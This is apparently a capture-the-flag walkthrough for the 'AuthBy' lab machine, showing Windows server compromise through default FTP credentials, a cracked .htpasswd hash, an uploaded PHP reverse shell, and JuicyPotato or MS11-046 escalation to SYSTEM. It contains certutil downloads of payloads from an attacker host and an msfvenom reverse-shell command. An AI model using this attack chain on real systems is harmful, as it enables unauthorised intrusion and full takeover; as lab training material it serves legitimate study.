# AuthBy

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.46
```

Open ports discovered:

- **21** — FTP (zFTPServer 6.0 build 2011-10-17)
  - `ftp-anon: Anonymous FTP login allowed (FTP code 230)`
- **242** — HTTP (Apache httpd 2.2.21 ((Win32) PHP/5.3.8))
- **3145**
- **3389** — RDP (Microsoft Terminal Service)

Explored the FTP server with an anonymous login:

```
ftp anonymous@192.168.207.46

ftp> ls -al
----------   1 root     root      5610496 Oct 18  2011 zFTPServer.exe
----------   1 root     root           25 Feb 10  2011 UninstallService.bat
----------   1 root     root      4284928 Oct 18  2011 Uninstall.exe
----------   1 root     root           17 Aug 13  2011 StopService.bat
----------   1 root     root           18 Aug 13  2011 StartService.bat
----------   1 root     root         8736 Nov 09  2011 Settings.ini
dr-xr-xr-x   1 root     root          512 Dec 16 13:01 log
----------   1 root     root         2275 Aug 09  2011 LICENSE.htm
----------   1 root     root           23 Feb 10  2011 InstallService.bat
dr-xr-xr-x   1 root     root          512 Nov 08  2011 extensions
dr-xr-xr-x   1 root     root          512 Nov 08  2011 certificates
dr-xr-xr-x   1 root     root          512 Jul 17 03:52 accounts
d--x--x--x   1 root     root          512 Dec 16 05:02 ..
d--x--x--x   1 root     root          512 Dec 16 05:02 .
```

Attempted to recursively download all files and folders from the FTP server:

```
mkdir ftp
wget -r -np -nH --user="anonymous" ftp://192.168.207.46
```

The downloaded folders were empty due to `550 Access denied`.

Explored `http://192.168.207.46:242`, which requires a login. The following common credentials were tried but did not work:

- `admin:admin`
- `admin:password`
- `root:root`
- `root:toor`

Ran `nmap` again with different flags:

```
nmap -sVC -p- -v -T4 -sT --open 192.168.207.46
21/tcp   open  ftp           zFTPServer 6.0 build 2011-10-17
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| total 9680
| ----------   1 root     root      5610496 Oct 18  2011 zFTPServer.exe
| ----------   1 root     root           25 Feb 10  2011 UninstallService.bat
| ----------   1 root     root      4284928 Oct 18  2011 Uninstall.exe
| ----------   1 root     root           17 Aug 13  2011 StopService.bat
| ----------   1 root     root           18 Aug 13  2011 StartService.bat
| ----------   1 root     root         8736 Nov 09  2011 Settings.ini
| dr-xr-xr-x   1 root     root          512 Dec 16 13:01 log
| ----------   1 root     root         2275 Aug 09  2011 LICENSE.htm
| ----------   1 root     root           23 Feb 10  2011 InstallService.bat
| dr-xr-xr-x   1 root     root          512 Nov 08  2011 extensions
| dr-xr-xr-x   1 root     root          512 Nov 08  2011 certificates
|_dr-xr-xr-x   1 root     root          512 Jul 17 03:52 accounts
242/tcp  open  http          Apache httpd 2.2.21 ((Win32) PHP/5.3.8)
|_http-title: 401 Authorization Required
| http-auth:
| HTTP/1.1 401 Authorization Required\x0D
|_  Basic realm=Qui e nuce nuculeum esse volt, frangit nucem!
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.2.21 (Win32) PHP/5.3.8
3145/tcp open  zftp-admin    zFTPServer admin
3389/tcp open  ms-wbt-server Microsoft Terminal Service
| ssl-cert: Subject: commonName=LIVDA
| Issuer: commonName=LIVDA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2026-07-15T19:52:47
| Not valid after:  2027-01-14T19:52:47
| MD5:     bcd7 e822 8179 65eb 0254 bdaa d3a4 7f8c
| SHA-1:   eef2 c653 c083 56b1 ac43 f25f c75c 7817 f8de 047d
|_SHA-256: 14db 13a6 5108 553a 7301 1d5f 8e0d 169b 84cc b1f4 5c1c cbfa ca14 6afc b5d8 44e3
|_ssl-date: 2026-12-16T05:54:07+00:00; 0s from scanner time.
| rdp-ntlm-info:
|   Target_Name: LIVDA
|   NetBIOS_Domain_Name: LIVDA
|   NetBIOS_Computer_Name: LIVDA
|   DNS_Domain_Name: LIVDA
|   DNS_Computer_Name: LIVDA
|   Product_Version: 6.0.6001
|_  System_Time: 2026-12-16T05:54:02+00:00
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

- Port **3145** — `zftp-admin`

Searched online for `zftp-admin`:

```
zFTPServer Administration is the management console for zFTPServer (now rebranded as ProVide Server), a Windows FTP/SFTP file transfer server. In network scans and lab boxes, you will often see it exposed as a zftp-admin service (commonly on port 3145).

Key Takeaways

• Rebrand & setup: If you are managing multi-user Windows access, check the ProVide Server multi-user administration guide for Start Menu/shortcut placement across accounts.
• Default credentials: Older or unhardened installations (and CTF/lab targets) have been documented with admin / admin — change default passwords immediately on real systems.
• Security advisory: ProVide/zFTPServer through version 13.1 has a high-severity CSRF flaw in the admin interface (NVD CVE-2020-11706); keep instances patched and restrict admin ports to trusted networks.
```

Logged in to the FTP server as `admin` using the default credentials:

```
ftp admin@192.168.207.46
Password: admin

ftp> ls -al
229 Entering Extended Passive Mode (|||2111|)
150 Opening connection for /bin/ls.
total 3
-r--r--r--   1 root     root           76 Nov 08  2011 index.php
-r--r--r--   1 root     root           45 Nov 08  2011 .htpasswd
-r--r--r--   1 root     root          161 Nov 08  2011 .htaccess
d--x--x--x   1 root     root          512 Dec 16 06:06 ..
d--x--x--x   1 root     root          512 Dec 16 06:06 .
```

Recursively downloaded all files and folders from the FTP server as `admin`:

```
wget -r -np -nH --user="admin" --password="admin" ftp://192.168.207.46
```

Explored `index.php`:

```
cat index.php
<center><pre>Qui e nuce nuculeum esse volt, frangit nucem!</pre></center>
```

Explored `.htaccess`:

```
cat .htaccess
AuthName "Qui e nuce nuculeum esse volt, frangit nucem!"
AuthType Basic
AuthUserFile c:\\wamp\www\.htpasswd
<Limit GET POST PUT>
Require valid-user
</Limit>
```

Explored `.htpasswd`:

```
offsec:$apr1$oRfRsc/K$UpYpplHDlaemqseM39Ugg0
```

- Found credentials

Cracked the password:

```
nano hash.txt
$apr1$oRfRsc/K$UpYpplHDlaemqseM39Ugg0

john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
...
elite            (?)
```

Explored `http://192.168.207.46:242` again:

- Logged in with `offsec:elite`
- Since `admin`'s FTP server is mapped to the web server hosted on port 242, uploading a PHP reverse shell to the FTP share allows it to be browsed to spawn a reverse shell

Uploaded a PHP reverse shell through the FTP server as `admin`:

```
ftp> put reverse_shell.php
```

Browsed to `http://192.168.207.46:242/reverse_shell2.php` and caught the reverse shell with `penelope`:

```
C:\wamp\bin\apache\Apache2.2.21>whoami
livda\apache
```

Retrieved the `local.txt` flag:

```
C:\wamp\bin\apache\Apache2.2.21>cd C:\Users\apache\Desktop
C:\Users\apache\Desktop>type local.txt
3c13b7672a123f69ab8dd0adc34c02e0
```

## Privilege escalation

Checked the current user privileges:

```
C:\Users\apache\Desktop>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Checked the system architecture:

```
echo %PROCESSOR_ARCHITECTURE%
x86

C:\Users\apache\Desktop>wmic OS get OSArchitecture
OSArchitecture
32-bit
```

Used JuicyPotato (32-bit version from https://github.com/ivanitlearning/Juicy-Potato-x86):

```
C:\Users\apache\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/privesc/JuicyPotato32.exe JuicyPotato.exe

msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.208 LPORT=4444 -f exe -o rev_shell32.exe -a x86 --platform windows
C:\Users\apache\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/rev_shell32.exe rev_shell.exe

C:\Users\apache\Desktop>JuicyPotato.exe -l 1337 -p rev_shell.exe -t *
Testing {4991D34B-80A1-4291-B697-000000000000} 1337
COM -> recv failed with error: 10038
```

Checked the system information:

```
C:\Users\apache\Desktop>systeminfo

Host Name:                 LIVDA
OS Name:                   Microsoftr Windows Serverr 2008 Standard
OS Version:                6.0.6001 Service Pack 1 Build 6001
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Server
OS Build Type:             Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:                92573-OEM-7502905-27565
Original Install Date:     12/19/2009, 11:25:57 AM
System Boot Time:          12/15/2026, 8:56:55 PM
System Manufacturer:       VMware, Inc.
System Model:              VMware Virtual Platform
System Type:               X86-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: x64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2650 Mhz
BIOS Version:              Phoenix Technologies LTD 6.00, 11/12/2020
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             en-us;English (United States)
Input Locale:              en-us;English (United States)
Time Zone:                 (GMT-08:00) Pacific Time (US & Canada)
Total Physical Memory:     2,047 MB
Available Physical Memory: 1,600 MB
Page File: Max Size:       1,985 MB
Page File: Available:      1,454 MB
Page File: In Use:         531 MB
Page File Location(s):     N/A
Domain:                    WORKGROUP
Logon Server:              N/A
Hotfix(s):                 N/A
Network Card(s):           N/A
```

Searched for another CLSID that matches the OS (https://github.com/ohpe/juicy-potato/tree/master/CLSID):

- TrustedInstaller — `{752073A1-23F2-4396-85F0-8FDB879ED0ED}`

Used JuicyPotato again and caught the reverse shell with `penelope`:

```
C:\Users\apache\Desktop>JuicyPotato.exe -l 1337 -p rev_shell.exe -t * -c "{752073A1-23F2-4396-85F0-8FDB879ED0ED}"
Testing {752073A1-23F2-4396-85F0-8FDB879ED0ED} 1337
....
[+] authresult 0
{752073A1-23F2-4396-85F0-8FDB879ED0ED};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

# penelope
C:\Windows\system32>whoami
whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\Windows\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
e305b83a1dfba36afad37c27e3082ed0
```

### Alternative Privilege Escalation — MS11-046 kernel exploit

MS11-046 (EDB-40564, CVE-2011-1249) is an `afd.sys` kernel-mode local privilege escalation affecting unpatched Windows Server 2008 SP1 x86 builds — the version running on this target. The exploit source is compiled for Windows with MinGW, downloaded to the target with `certutil`, and executed to spawn a command shell as `NT AUTHORITY\SYSTEM`.

```
i686-w64-mingw32-gcc MS11-046.c -o MS11-046.exe -lws2_32
certutil.exe -f -urlcache http://192.168.45.208:9001/MS11-046.exe MS11-046.exe
.\MS11-046.exe
```

Credit: [Mihail Pana — Proving Grounds Walkthrough: AuthBy](https://medium.com/@pana.mihail/proving-grounds-walkthrough-authby-07d021b6543d)
